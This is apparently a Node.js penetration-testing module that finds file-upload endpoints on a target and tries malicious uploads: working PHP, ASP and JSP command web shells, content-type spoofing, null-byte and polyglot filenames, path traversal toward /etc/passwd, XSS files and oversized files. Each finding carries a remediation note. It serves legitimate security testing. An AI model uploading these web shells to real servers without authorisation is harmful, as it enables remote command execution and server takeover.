const SecurityScanner = require('./security-scanner');
const crypto = require('crypto');
const FormData = require('form-data');

class FileUploadSecurityTester extends SecurityScanner {
  constructor(config = {}) {
    super(config);
    this.uploadEndpoints = [];
    this.maliciousFiles = this.generateMaliciousFiles();
  }

  generateMaliciousFiles() {
    return {
      // Web shells and backdoors
      phpWebShell: {
        filename: 'shell.php',
        content: '<?php if(isset($_GET["cmd"])) { system($_GET["cmd"]); } ?>',
        contentType: 'application/x-php',
        risk: 'critical'
      },
      aspWebShell: {
        filename: 'shell.asp',
        content: '<%eval request("cmd")%>',
        contentType: 'application/x-asp',
        risk: 'critical'
      },
      jspWebShell: {
        filename: 'shell.jsp',
        content: '<%if(request.getParameter("cmd")!=null){java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream();int a = -1;byte[] b = new byte[2048];while((a=in.read(b))!=-1){out.println(new String(b));}}%>',
        contentType: 'application/x-jsp',
        risk: 'critical'
      },
      
      // File type confusion
      doubleExtension: {
        filename: 'image.jpg.php',
        content: '<?php phpinfo(); ?>',
        contentType: 'image/jpeg',
        risk: 'high'
      },
      nullByte: {
        filename: 'image.php\x00.jpg',
        content: '<?php phpinfo(); ?>',
        contentType: 'image/jpeg',
        risk: 'high'
      },
      upperCaseExtension: {
        filename: 'script.PHP',
        content: '<?php phpinfo(); ?>',
        contentType: 'text/plain',
        risk: 'medium'
      },
      
      // Executable files
      windowsExecutable: {
        filename: 'malware.exe',
        content: 'MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff',
        contentType: 'application/octet-stream',
        risk: 'high'
      },
      linuxExecutable: {
        filename: 'malware.sh',
        content: '#!/bin/bash\necho "System compromised"',
        contentType: 'application/x-sh',
        risk: 'high'
      },
      
      // Archive bombs
      zipBomb: {
        filename: 'bomb.zip',
        content: this.generateZipBomb(),
        contentType: 'application/zip',
        risk: 'medium'
      },
      
      // XSS payloads in files
      htmlXSS: {
        filename: 'xss.html',
        content: '<html><body><script>alert("XSS")</script></body></html>',
        contentType: 'text/html',
        risk: 'medium'
      },
      svgXSS: {
        filename: 'xss.svg',
        content: '<svg onload="alert(\'XSS\')" xmlns="http://www.w3.org/2000/svg"><rect width="100" height="100"/></svg>',
        contentType: 'image/svg+xml',
        risk: 'medium'
      },
      
      // Path traversal
      pathTraversal: {
        filename: '../../../etc/passwd',
        content: 'test content',
        contentType: 'text/plain',
        risk: 'high'
      },
      windowsPathTraversal: {
        filename: '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
        content: 'test content',
        contentType: 'text/plain',
        risk: 'high'
      },
      
      // Large files
      oversizedFile: {
        filename: 'large.txt',
        content: 'A'.repeat(100 * 1024 * 1024), // 100MB
        contentType: 'text/plain',
        risk: 'medium'
      },
      
      // Polyglot files
      polyglot: {
        filename: 'polyglot.jpg',
        content: '\xFF\xD8\xFF\xE0\x00\x10JFIF<?php phpinfo(); ?>',
        contentType: 'image/jpeg',
        risk: 'high'
      },
      
      // Office documents with macros
      docxWithMacro: {
        filename: 'document.docx',
        content: this.generateMaliciousDocx(),
        contentType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
        risk: 'medium'
      }
    };
  }

  generateZipBomb() {
    // Simplified zip bomb structure
    return 'PK\x03\x04\x14\x00\x00\x00\x08\x00' + 'A'.repeat(100);
  }

  generateMaliciousDocx() {
    // Simplified malicious DOCX structure
    return 'PK\x03\x04\x14\x00\x06\x00\x08\x00\x00\x00!\x00' + 'A'.repeat(100);
  }

  async runFileUploadSecurityTest() {
    console.log('Starting comprehensive file upload security testing...');
    console.log(`Target: ${this.config.baseUrl}`);
    
    const testResults = {
      timestamp: new Date().toISOString(),
      target: this.config.baseUrl,
      testType: 'file_upload_security_test',
      uploadEndpoints: [],
      vulnerabilities: [],
      fileTests: [],
      summary: {
        endpointsTested: 0,
        filesUploaded: 0,
        vulnerabilitiesFound: 0,
        criticalIssues: 0,
        highIssues: 0,
        mediumIssues: 0
      }
    };

    try {
      // Phase 1: Upload Endpoint Discovery
      console.log('\n=== Phase 1: Upload Endpoint Discovery ===');
      await this.discoverUploadEndpoints();
      
      // Phase 2: File Extension Testing
      console.log('\n=== Phase 2: File Extension Testing ===');
      await this.testFileExtensions();
      
      // Phase 3: Content Type Testing
      console.log('\n=== Phase 3: Content Type Testing ===');
      await this.testContentTypes();
      
      // Phase 4: File Size Testing
      console.log('\n=== Phase 4: File Size Testing ===');
      await this.testFileSizes();
      
      // Phase 5: Malicious File Testing
      console.log('\n=== Phase 5: Malicious File Testing ===');
      await this.testMaliciousFiles();
      
      // Phase 6: Path Traversal Testing
      console.log('\n=== Phase 6: Path Traversal Testing ===');
      await this.testPathTraversal();
      
      // Phase 7: File Execution Testing
      console.log('\n=== Phase 7: File Execution Testing ===');
      await this.testFileExecution();

      testResults.uploadEndpoints = this.uploadEndpoints;
      testResults.vulnerabilities = this.vulnerabilities;
      testResults.summary = this.generateFileUploadTestSummary();

      return testResults;
      
    } catch (error) {
      console.error('File upload security test failed:', error);
      throw error;
    }
  }

  async discoverUploadEndpoints() {
    console.log('Discovering file upload endpoints...');
    
    const uploadPaths = [
      '/upload',
      '/api/upload',
      '/api/files',
      '/api/file/upload',
      '/files/upload',
      '/media/upload',
      '/assets/upload',
      '/documents/upload',
      '/images/upload',
      '/api/media',
      '/api/documents',
      '/api/images',
      '/api/attachments',
      '/attachments/upload',
      '/profile/avatar',
      '/user/profile/image',
      '/api/profile/photo'
    ];

    for (const path of uploadPaths) {
      try {
        // Test GET request first to see if endpoint exists
        const getResponse = await this.makeRequest(path);
        
        if (getResponse.status !== 404) {
          // Test POST with multipart/form-data
          const formData = new FormData();
          formData.append('file', Buffer.from('test'), 'test.txt');
          
          const postResponse = await this.makeRequest(path, {
            method: 'POST',
            body: formData,
            headers: formData.getHeaders()
          });
          
          this.uploadEndpoints.push({
            path: path,
            getStatus: getResponse.status,
            postStatus: postResponse.status,
            acceptsUploads: postResponse.status !== 404 && postResponse.status !== 405,
            contentType: postResponse.headers.get('content-type')
          });
          
          if (postResponse.status >= 200 && postResponse.status < 400) {
            console.log(`Found upload endpoint: ${path} (Status: ${postResponse.status})`);
          }
        }
        
      } catch (error) {
        // Endpoint doesn't exist or network error
      }
    }

    console.log(`Discovered ${this.uploadEndpoints.filter(ep => ep.acceptsUploads).length} upload endpoints`);
  }

  async testFileExtensions() {
    console.log('Testing file extension validation...');
    
    const dangerousExtensions = [
      'php', 'php3', 'php4', 'php5', 'phtml',
      'asp', 'aspx', 'jsp', 'jspx',
      'exe', 'bat', 'cmd', 'com', 'scr',
      'sh', 'bash', 'csh', 'ksh',
      'py', 'rb', 'pl', 'jar',
      'htaccess', 'config', 'ini'
    ];

    const activeEndpoints = this.uploadEndpoints.filter(ep => ep.acceptsUploads);
    
    for (const endpoint of activeEndpoints) {
      for (const ext of dangerousExtensions) {
        try {
          const filename = `test.${ext}`;
          const content = this.getTestContentForExtension(ext);
          
          const uploadResult = await this.uploadFile(endpoint.path, filename, content, 'text/plain');
          
          if (uploadResult.success) {
            this.addVulnerability({
              type: 'Dangerous File Extension Allowed',
              severity: this.getExtensionSeverity(ext),
              description: `File with dangerous extension '${ext}' was uploaded successfully`,
              recommendation: 'Implement file extension whitelist and proper validation',
              endpoint: endpoint.path,
              evidence: `Successfully uploaded: ${filename}`,
              filename: filename
            });
          }
          
        } catch (error) {
          // Upload failed - this is expected for dangerous extensions
        }
      }
    }
  }

  async testContentTypes() {
    console.log('Testing content type validation...');
    
    const activeEndpoints = this.uploadEndpoints.filter(ep => ep.acceptsUploads);
    
    for (const endpoint of activeEndpoints) {
      // Test content type spoofing
      const spoofingTests = [
        {
          filename: 'malicious.php',
          content: '<?php phpinfo(); ?>',
          declaredType: 'image/jpeg',
          actualType: 'application/x-php'
        },
        {
          filename: 'script.js',
          content: 'alert("XSS")',
          declaredType: 'text/plain',
          actualType: 'application/javascript'
        },
        {
          filename: 'shell.asp',
          content: '<%eval request("cmd")%>',
          declaredType: 'image/png',
          actualType: 'application/x-asp'
        }
      ];

      for (const test of spoofingTests) {
        try {
          const uploadResult = await this.uploadFile(
            endpoint.path, 
            test.filename, 
            test.content, 
            test.declaredType
          );
          
          if (uploadResult.success) {
            this.addVulnerability({
              type: 'Content Type Validation Bypass',
              severity: 'high',
              description: `Content type spoofing allowed: ${test.actualType} uploaded as ${test.declaredType}`,
              recommendation: 'Implement server-side file type detection and validation',
              endpoint: endpoint.path,
              evidence: `File ${test.filename} uploaded with spoofed content type`,
              filename: test.filename,
              declaredType: test.declaredType,
              actualType: test.actualType
            });
          }
          
        } catch (error) {
          // Upload failed - this is good for malicious content
        }
      }
    }
  }

  async testFileSizes() {
    console.log('Testing file size validation...');
    
    const activeEndpoints = this.uploadEndpoints.filter(ep => ep.acceptsUploads);
    
    for (const endpoint of activeEndpoints) {
      // Test oversized files
      const sizesToTest = [
        { size: 1024 * 1024, name: '1MB' },
        { size: 10 * 1024 * 1024, name: '10MB' },
        { size: 100 * 1024 * 1024, name: '100MB' }
      ];

      for (const sizeTest of sizesToTest) {
        try {
          const largeContent = 'A'.repeat(sizeTest.size);
          const filename = `large_${sizeTest.name}.txt`;
          
          const uploadResult = await this.uploadFile(
            endpoint.path, 
            filename, 
            largeContent, 
            'text/plain'
          );
          
          if (uploadResult.success) {
            this.addVulnerability({
              type: 'File Size Limit Bypass',
              severity: sizeTest.size > 50 * 1024 * 1024 ? 'high' : 'medium',
              description: `Large file (${sizeTest.name}) uploaded successfully`,
              recommendation: 'Implement proper file size limits and validation',
              endpoint: endpoint.path,
              evidence: `Successfully uploaded ${sizeTest.name} file`,
              fileSize: sizeTest.size
            });
          }
          
        } catch (error) {
          // Upload failed due to size limit - this is expected
        }
      }
    }
  }

  async testMaliciousFiles() {
    console.log('Testing malicious file upload...');
    
    const activeEndpoints = this.uploadEndpoints.filter(ep => ep.acceptsUploads);
    
    for (const endpoint of activeEndpoints) {
      for (const [fileType, fileData] of Object.entries(this.maliciousFiles)) {
        try {
          const uploadResult = await this.uploadFile(
            endpoint.path,
            fileData.filename,
            fileData.content,
            fileData.contentType
          );
          
          if (uploadResult.success) {
            this.addVulnerability({
              type: 'Malicious File Upload',
              severity: fileData.risk,
              description: `Malicious file type '${fileType}' uploaded successfully`,
              recommendation: 'Implement comprehensive file validation and malware scanning',
              endpoint: endpoint.path,
              evidence: `Successfully uploaded: ${fileData.filename}`,
              filename: fileData.filename,
              fileType: fileType,
              uploadPath: uploadResult.path
            });

            // Test if the uploaded file can be accessed/executed
            if (uploadResult.path) {
              await this.testUploadedFileAccess(uploadResult.path, fileData);
            }
          }
          
        } catch (error) {
          // Upload failed - this is good for malicious files
        }
      }
    }
  }

  async testPathTraversal() {
    console.log('Testing path traversal in file uploads...');
    
    const activeEndpoints = this.uploadEndpoints.filter(ep => ep.acceptsUploads);
    
    const pathTraversalTests = [
      '../../../etc/passwd',
      '..\\..\\..\\windows\\system32\\drivers\\etc\\hosts',
      '....//....//....//etc/passwd',
      '..%2F..%2F..%2Fetc%2Fpasswd',
      '..%252f..%252f..%252fetc%252fpasswd'
    ];

    for (const endpoint of activeEndpoints) {
      for (const maliciousPath of pathTraversalTests) {
        try {
          const uploadResult = await this.uploadFile(
            endpoint.path,
            maliciousPath,
            'malicious content',
            'text/plain'
          );
          
          if (uploadResult.success) {
            this.addVulnerability({
              type: 'Path Traversal in File Upload',
              severity: 'high',
              description: `Path traversal attack succeeded in file upload`,
              recommendation: 'Sanitize file names and validate upload paths',
              endpoint: endpoint.path,
              evidence: `File uploaded with path: ${maliciousPath}`,
              filename: maliciousPath
            });
          }
          
        } catch (error) {
          // Upload failed - this is good for path traversal attempts
        }
      }
    }
  }

  async testFileExecution() {
    console.log('Testing file execution after upload...');
    
    // This tests if uploaded files can be executed by accessing them directly
    const executableTests = [
      {
        filename: 'test.php',
        content: '<?php echo "EXECUTION_TEST_SUCCESS"; ?>',
        indicator: 'EXECUTION_TEST_SUCCESS'
      },
      {
        filename: 'test.jsp',
        content: '<%out.print("EXECUTION_TEST_SUCCESS");%>',
        indicator: 'EXECUTION_TEST_SUCCESS'
      },
      {
        filename: 'test.asp',
        content: '<%response.write("EXECUTION_TEST_SUCCESS")%>',
        indicator: 'EXECUTION_TEST_SUCCESS'
      }
    ];

    const activeEndpoints = this.uploadEndpoints.filter(ep => ep.acceptsUploads);
    
    for (const endpoint of activeEndpoints) {
      for (const test of executableTests) {
        try {
          const uploadResult = await this.uploadFile(
            endpoint.path,
            test.filename,
            test.content,
            'text/plain'
          );
          
          if (uploadResult.success && uploadResult.path) {
            // Try to access the uploaded file
            await this.testUploadedFileExecution(uploadResult.path, test.indicator, endpoint.path);
          }
          
        } catch (error) {
          // Upload or execution test failed
        }
      }
    }
  }

  async uploadFile(endpoint, filename, content, contentType) {
    try {
      const formData = new FormData();
      formData.append('file', Buffer.from(content), {
        filename: filename,
        contentType: contentType
      });

      const response = await this.makeRequest(endpoint, {
        method: 'POST',
        body: formData,
        headers: formData.getHeaders()
      });

      const responseText = await response.text();
      const uploadPath = this.extractUploadPath(responseText);

      return {
        success: response.status >= 200 && response.status < 400,
        status: response.status,
        response: responseText,
        path: uploadPath
      };
      
    } catch (error) {
      return {
        success: false,
        error: error.message
      };
    }
  }

  extractUploadPath(responseText) {
    // Try to extract the upload path from response
    const pathPatterns = [
      /["']([^"']*\/[^"']*\.(php|asp|jsp|html|js)[^"']*)["']/i,
      /path['":\s]*["']([^"']+)["']/i,
      /url['":\s]*["']([^"']+)["']/i,
      /location['":\s]*["']([^"']+)["']/i
    ];

    for (const pattern of pathPatterns) {
      const match = responseText.match(pattern);
      if (match) {
        return match[1];
      }
    }

    return null;
  }

  async testUploadedFileAccess(uploadPath, fileData) {
    try {
      const response = await this.makeRequest(uploadPath);
      
      if (response.status === 200) {
        const content = await response.text();
        
        // Check if the file content indicates successful access
        if (this.isFileAccessSuccessful(content, fileData)) {
          this.addVulnerability({
            type: 'Uploaded File Direct Access',
            severity: 'high',
            description: 'Uploaded file is directly accessible via web server',
            recommendation: 'Store uploaded files outside web root or implement access controls',
            endpoint: uploadPath,
            evidence: `Uploaded file accessible at: ${uploadPath}`,
            filename: fileData.filename
          });
        }
      }
      
    } catch (error) {
      // File might not be accessible - this is good
    }
  }

  async testUploadedFileExecution(uploadPath, indicator, originalEndpoint) {
    try {
      const response = await this.makeRequest(uploadPath);
      
      if (response.status === 200) {
        const content = await response.text();
        
        if (content.includes(indicator)) {
          this.addVulnerability({
            type: 'Server-Side Code Execution',
            severity: 'critical',
            description: 'Uploaded file executed by web server',
            recommendation: 'Disable script execution in upload directories and validate file types',
            endpoint: originalEndpoint,
            evidence: `Code execution confirmed at: ${uploadPath}`,
            executionPath: uploadPath,
            indicator: indicator
          });
        }
      }
      
    } catch (error) {
      // Execution failed - this is good
    }
  }

  isFileAccessSuccessful(content, fileData) {
    // Check for various indicators that the file was accessed successfully
    const indicators = [
      'php', 'asp', 'jsp', 'script',
      fileData.filename, 'uploaded', 'success'
    ];

    return indicators.some(indicator => 
      content.toLowerCase().includes(indicator.toLowerCase())
    );
  }

  getTestContentForExtension(extension) {
    const contentMap = {
      'php': '<?php echo "PHP_TEST"; ?>',
      'asp': '<%response.write("ASP_TEST")%>',
      'jsp': '<%out.print("JSP_TEST");%>',
      'exe': 'MZ\x90\x00',
      'sh': '#!/bin/bash\necho "SHELL_TEST"',
      'py': 'print("PYTHON_TEST")',
      'rb': 'puts "RUBY_TEST"',
      'pl': 'print "PERL_TEST";'
    };

    return contentMap[extension] || 'TEST_CONTENT';
  }

  getExtensionSeverity(extension) {
    const criticalExts = ['php', 'asp', 'jsp', 'exe', 'sh', 'bat', 'cmd'];
    const highExts = ['py', 'rb', 'pl', 'jar', 'htaccess'];
    
    if (criticalExts.includes(extension)) return 'critical';
    if (highExts.includes(extension)) return 'high';
    return 'medium';
  }

  generateFileUploadTestSummary() {
    const vulnerabilities = this.vulnerabilities;
    
    return {
      endpointsTested: this.uploadEndpoints.length,
      filesUploaded: Object.keys(this.maliciousFiles).length * this.uploadEndpoints.filter(ep => ep.acceptsUploads).length,
      vulnerabilitiesFound: vulnerabilities.length,
      criticalIssues: vulnerabilities.filter(v => v.severity === 'critical').length,
      highIssues: vulnerabilities.filter(v => v.severity === 'high').length,
      mediumIssues: vulnerabilities.filter(v => v.severity === 'medium').length,
      lowIssues: vulnerabilities.filter(v => v.severity === 'low').length,
      uploadEndpointsFound: this.uploadEndpoints.filter(ep => ep.acceptsUploads).length,
      vulnerabilityTypes: [...new Set(vulnerabilities.map(v => v.type))],
      riskScore: this.calculateFileUploadRiskScore()
    };
  }

  calculateFileUploadRiskScore() {
    const vulnerabilities = this.vulnerabilities;
    const criticalCount = vulnerabilities.filter(v => v.severity === 'critical').length;
    const highCount = vulnerabilities.filter(v => v.severity === 'high').length;
    const mediumCount = vulnerabilities.filter(v => v.severity === 'medium').length;
    
    return (criticalCount * 15) + (highCount * 8) + (mediumCount * 3);
  }
}

// Run file upload security test if this file is executed directly
if (require.main === module) {
  const config = {
    baseUrl: process.env.UPLOAD_TEST_TARGET || 'http://localhost:3000',
    timeout: 30000 // Longer timeout for file uploads
  };

  async function runUploadSecTest() {
    const uploadTester = new FileUploadSecurityTester(config);
    
    try {
      console.log('📁 FILE UPLOAD SECURITY TESTER');
      console.log('This tool performs comprehensive file upload security testing.');
      console.log('Only use on applications you own or have explicit permission to test.');
      console.log('Starting test in 3 seconds...\n');
      
      await new Promise(resolve => setTimeout(resolve, 3000));
      
      const results = await uploadTester.runFileUploadSecurityTest();
      
      console.log('\n=== FILE UPLOAD SECURITY TEST RESULTS ===');
      console.log(`Upload Endpoints Found: ${results.summary.uploadEndpointsFound}`);
      console.log(`Endpoints Tested: ${results.summary.endpointsTested}`);
      console.log(`Files Uploaded: ${results.summary.filesUploaded}`);
      console.log(`Vulnerabilities Found: ${results.summary.vulnerabilitiesFound}`);
      console.log(`Risk Score: ${results.summary.riskScore}`);
      console.log(`Critical Issues: ${results.summary.criticalIssues}`);
      console.log(`High Issues: ${results.summary.highIssues}`);
      console.log(`Medium Issues: ${results.summary.mediumIssues}`);
      console.log(`Vulnerability Types: ${results.summary.vulnerabilityTypes.join(', ')}`);
      
      // Save detailed results
      const fs = require('fs').promises;
      const filename = `file-upload-security-test-${Date.now()}.json`;
      await fs.writeFile(filename, JSON.stringify(results, null, 2));
      console.log(`\nDetailed report saved to: ${filename}`);
      
      // Exit with error code if critical vulnerabilities found
      const hasCriticalIssues = results.summary.criticalIssues > 0;
      process.exit(hasCriticalIssues ? 1 : 0);
      
    } catch (error) {
      console.error('File upload security test failed:', error);
      process.exit(1);
    }
  }
  
  runUploadSecTest();
}

module.exports = FileUploadSecurityTester;